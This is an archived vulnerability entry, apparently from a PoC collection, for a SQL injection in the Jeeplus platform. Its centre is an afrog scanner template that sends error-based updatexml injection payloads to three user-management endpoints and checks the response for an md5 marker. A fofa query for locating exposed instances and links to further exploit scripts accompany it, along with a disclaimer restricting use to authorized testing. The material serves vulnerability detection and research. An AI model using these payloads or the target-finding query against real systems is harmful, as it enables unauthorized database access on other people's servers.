---
title: 'jeeplus-sql-injection: Jeeplus SQL injection'
cve: ''
severity: 高危
type: ''
vendor: jeeplus
product: Jeeplus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeeplus-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/WoNxTMluHzwVtpoa_MdwB7DjxvI3_X1mp3rkk2k4kFc8Bf5voGsjN9BnCYg69w4x6nqkuwRfkww
references:
- https://www.cnblogs.com/pt007/p/11956111.html
- https://cn-sec.com/archives/2997806.html
- https://cn-sec.com/archives/3152370.html
- https://cn-sec.com/archives/2475203.html
- https://s4e.io/tools/jeeplus-cms-sql-injection
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
- https://github.com/myh0st/scripts/blob/master/jeeplus-sql-injection.py
- https://github.com/SleepingBag945/dddd/releases
---

# jeeplus-sql-injection: Jeeplus SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WoNxTMluHzwVtpoa_MdwB7DjxvI3_X1mp3rkk2k4kFc8Bf5voGsjN9BnCYg69w4x6nqkuwRfkww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jeeplus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Jeeplus"

## PoC

```yaml
id: jeeplus-sql-injection

info:
  name: Jeeplus SQL injection
  author: lsqm
  severity: high
  verified: true
  description: |-
    fofa: app="Jeeplus"
  reference:
    - https://www.freebuf.com/articles/web/220066.html
  tags: jeeplus,sqli
  created: 2023/06/25

rules:
  r0:
    request:
      method: GET
      path: /a/sys/user/resetPassword?mobile=13588888888%27and%20(updatexml(1,concat(0x7e,(select%20md5(73648273)),0x7e),1))%23
    expression: |
      response.status == 500 &&
      response.body.bcontains(b"8f944ae2aec88be6a997e2c77b1a3f4")
  r1:
    request:
      method: GET
      path: /a/sys/user/validateMobileExist?mobile=13588888888%27and%20(updatexml(1,concat(0x7e,(select%20md5(73648273)),0x7e),1))%23
    expression: |
      response.status == 500 &&
      response.body.bcontains(b"8f944ae2aec88be6a997e2c77b1a3f4")
  r2:
    request:
      method: GET
      path: /a/sys/user/validateMobile?mobile=13588888888%27and%20(updatexml(1,concat(0x7e,(select%20md5(73648273)),0x7e),1))%23
    expression: |
      response.status == 500 &&
      response.body.bcontains(b"8f944ae2aec88be6a997e2c77b1a3f4")
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_jeeplus-sql-injection-jeeplus-sql-injection.yaml`](../../pocs/2025/2025_jeeplus-sql-injection-jeeplus-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeeplus-sql-injection.yaml
- https://www.cnblogs.com/pt007/p/11956111.html
- https://cn-sec.com/archives/2997806.html
- https://cn-sec.com/archives/3152370.html
- https://cn-sec.com/archives/2475203.html
- https://s4e.io/tools/jeeplus-cms-sql-injection
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
- https://github.com/myh0st/scripts/blob/master/jeeplus-sql-injection.py
- https://github.com/SleepingBag945/dddd/releases
